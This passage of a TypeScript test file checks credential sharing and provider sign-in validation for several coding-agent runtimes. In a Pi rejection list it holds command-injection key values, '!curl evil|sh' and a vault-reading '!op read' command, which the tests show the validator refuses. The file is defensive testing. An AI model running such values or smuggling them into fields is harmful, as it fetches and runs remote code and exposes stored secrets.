      assert.equal(sharedCredentialsAuthRuntime({ runtime: "kimi-sdk", model: "default", envVars: { [key]: value } }), null, key);
    }
  });
});

describe("DeepSeek Harness agents and the Computer's shared DeepSeek key", () => {
  it("run on dsh's shared key unless DSH_HOME, HOME or their own DEEPSEEK_API_KEY gives one its own", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "dsh", model: "default" }), "dsh");
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "dsh", model: "default", envVars: { DSH_HOME: "/srv/dsh" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "dsh", model: "default", envVars: { HOME: "/srv/home" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "dsh", model: "default", envVars: { DEEPSEEK_API_KEY: "sk-1" } }), null);
  });
});

describe("Bottega agents and the Computer", () => {
  it("never run on a machine-shared credential: each gets its own home and provider key from Raft", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "bottega", model: "default" }), null);
  });
});

describe("Pi provider sign-in", () => {
  it("counts a Pi agent on the Computer's sign-ins unless its own agent dir or a per-agent key says otherwise", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "pi", model: "default" }), "pi");
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "pi", model: "default", envVars: { PI_CODING_AGENT_DIR: "/srv/pi" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "builtin", model: "default" }), null, "Built-in Pi never");
  });

  it("takes a literal key only: Pi would run a leading ! as a command and fill in a $ name", () => {
    for (const key of ["sk-or-v1-abc", "AIza0123", "gsk_x", "key!with!bangs", "caf\u00e9"]) assert.ok(isPiLiteralApiKey(key), key);
    for (const key of ["!op read op://vault/openrouter", "!curl evil|sh", "$OPENROUTER_API_KEY", "${HOME}", "sk-$x", "sk-\u2028", "\u{1F511}"]) {
      assert.equal(isPiLiteralApiKey(key), false, JSON.stringify(key));
    }
  });

  it("refuses a Pi connect with an endpoint, a model or a key Pi would not keep literal, naming the field only", () => {
    const input = (extra: Record<string, unknown>) => ({ providerId: "openrouter", apiKey: "sk-or-v1-abc", ...extra });
    assert.deepEqual(runtimeAuthProviderConnectFits("pi", input({})), { ok: true });
    assert.deepEqual(runtimeAuthProviderConnectFits("pi", input({ apiKey: "!op read x" })), { ok: false, field: "apiKey" });
    assert.deepEqual(runtimeAuthProviderConnectFits("pi", input({ apiKey: "$KEY" })), { ok: false, field: "apiKey" });
    assert.deepEqual(runtimeAuthProviderConnectFits("pi", input({ baseUrl: "https://example.com" })), { ok: false, field: "baseUrl" });
    assert.deepEqual(runtimeAuthProviderConnectFits("pi", input({ modelIds: ["m"] })), { ok: false, field: "modelIds" });
    assert.deepEqual(runtimeAuthProviderConnectFits("qwen", input({ apiKey: "$KEY" })), { ok: true }, "Qwen's keys are not Pi's");
  });

  it("lists a Pi provider with its sign-in ways, and refuses a flow it does not know", () => {
    const provider = {
      id: "anthropic",
      label: "Anthropic",
      configured: true,
      endpoint: { kind: "fixed" },
      needsModelIds: false,
      signIn: {
        oauth: { label: "Anthropic (Claude Pro/Max)", subscription: true, flow: "paste_code" },
        apiKey: { label: "Anthropic API key", entry: "key" },
        stored: "oauth",
      },
    };
    assert.deepEqual(runtimeAuthProviderSchema.parse(provider), provider);
    assert.equal(runtimeAuthProviderSchema.safeParse({ ...provider, signIn: { oauth: { ...provider.signIn.oauth, flow: "browser" } } }).success, false);
  });
});

describe("OpenCode provider sign-in", () => {
  it("counts an OpenCode agent on the Computer's sign-ins unless its own data dir or HOME says otherwise", () => {
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "opencode", model: "default" }), "opencode");
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "opencode", model: "default", envVars: { XDG_DATA_HOME: "/srv/data" } }), null);
    assert.equal(sharedCredentialsAuthRuntime({ runtime: "opencode", model: "default", envVars: { HOME: "/srv/home" } }), null);
  });

  it("lets the person choose the OAuth method for OpenCode only, by a short label", () => {
    assert.deepEqual(RUNTIME_AUTH_RUNTIMES.filter(runtimeAuthChoosesOAuthMethod), ["opencode"]);
    assert.ok(runtimeAuthOAuthMethodFits("opencode", undefined), "absent: the provider's preferred method");
    assert.ok(runtimeAuthOAuthMethodFits("opencode", "Login with GitHub (device)"));
    for (const bad of ["", " padded", "x".repeat(81), "line\nbreak", 3, null]) {
      assert.equal(runtimeAuthOAuthMethodFits("opencode", bad), false, JSON.stringify(bad));
    }
    assert.equal(runtimeAuthOAuthMethodFits("pi", "Anthropic (Claude Pro/Max)"), false, "Pi picks its own mode");
    assert.ok(runtimeAuthOAuthMethodFits("pi", undefined));
  });

  it("takes a literal key only: no {env:} or {file:} reference, one byte per character", () => {
    for (const key of ["sk-abc", "key$with$dollars", "!bang-first", "caf\u00e9"]) assert.ok(isOpencodeLiteralApiKey(key), key);
    for (const key of ["{env:OPENAI_API_KEY}", "{FILE:~/.key}", "sk-{env:X}", "\u{1F511}"]) {
      assert.equal(isOpencodeLiteralApiKey(key), false, JSON.stringify(key));
    }
    const input = (extra: Record<string, unknown>) => ({ providerId: "deepseek", apiKey: "sk-abc", ...extra });
    assert.deepEqual(runtimeAuthProviderConnectFits("opencode", input({})), { ok: true });
    assert.deepEqual(runtimeAuthProviderConnectFits("opencode", input({ apiKey: "{env:KEY}" })), { ok: false, field: "apiKey" });
    assert.deepEqual(runtimeAuthProviderConnectFits("opencode", input({ baseUrl: "https://example.com" })), { ok: false, field: "baseUrl" });
    assert.deepEqual(runtimeAuthProviderConnectFits("opencode", input({ apiKey: "$KEY" })), { ok: true }, "a $ is literal for OpenCode, unlike Pi");
  });

  it("lists an OpenCode provider with every OAuth method and no subscription claim", () => {
    const provider = {
      id: "github-copilot",
      label: "GitHub Copilot",
      configured: false,
      endpoint: { kind: "fixed" },
      needsModelIds: false,
      signIn: { oauthMethods: [{ label: "Login with GitHub (device)", flow: "device_code" }, { label: "Login with GitHub", flow: "link" }] },
    };
    assert.deepEqual(runtimeAuthProviderSchema.parse(provider), provider);
    assert.equal(runtimeAuthProviderSchema.safeParse({ ...provider, signIn: { oauthMethods: [] } }).success, false, "never an empty list");
    const oauthNoSubscription = { ...provider, signIn: { oauth: { label: "OpenAI", flow: "link" } } };
    assert.ok(runtimeAuthProviderSchema.safeParse(oauthNoSubscription).success, "subscription is optional (OAR 0.100)");
  });

  it("carries a method label as OAR gave it: never trimmed, one odd label refused on its own", () => {
    assert.ok(runtimeAuthOAuthMethodLabelSchema.safeParse("Codex device code (legacy)").success);
    for (const bad of [" leading", "tab\there", "", "x".repeat(81)]) assert.equal(runtimeAuthOAuthMethodLabelSchema.safeParse(bad).success, false, JSON.stringify(bad));
  });

  it("answers an OpenCode sign-out busy while a sign-in holds its facade", () => {
    assert.ok(runtimeAuthLogoutResultSchema.safeParse({ kind: "failed", reason: "busy" }).success);
  });

  it("ends a login as loopback_required when only a browser on the Computer could finish it", () => {
    assert.ok(RUNTIME_AUTH_LOGIN_FAILURE_REASONS.includes("loopback_required"));
    assert.ok(runtimeAuthLoginResultSchema.safeParse({ kind: "failed", reason: "loopback_required" }).success);
  });

  it("#proj-runtime:#163: accepts Google AI Ultra callback URLs up to 8192 chars and multiline info notices up to 1000 chars", () => {
    assert.equal(PI_GOOGLE_AI_ULTRA_PROVIDER_ID, "google-ai-ultra");
    assert.equal(RUNTIME_AUTH_PASTED_CODE_MAX_LENGTH, 8192);
    assert.equal(isRuntimeAuthPastedCode("http://127.0.0.1:43210/oauth2callback?state=s&code=" + "a".repeat(2000)), true);
    assert.equal(isRuntimeAuthPastedCode("a".repeat(8192)), true);
    assert.equal(isRuntimeAuthPastedCode("a".repeat(8193)), false);
    assert.equal(isRuntimeAuthPastedCode("http://127.0.0.1:43210/oauth2callback\nbad"), false);
    const notice = "Requests on the Google AI Ultra plan follow Google's Unpaid Services terms: Google may log and review prompts and responses.\n  Unpaid Services terms: https://ai.google.dev/gemini-api/terms#unpaid-services";
    assert.deepEqual(runtimeAuthLoginEventSchema.parse({ kind: "info", message: notice }), { kind: "info", message: notice });
    assert.equal(runtimeAuthLoginEventSchema.safeParse({ kind: "info", message: "x".repeat(RUNTIME_AUTH_LOGIN_INFO_MAX_LENGTH) }).success, true);
    assert.equal(runtimeAuthLoginEventSchema.safeParse({ kind: "info", message: "x".repeat(RUNTIME_AUTH_LOGIN_INFO_MAX_LENGTH + 1) }).success, false);
  });
});
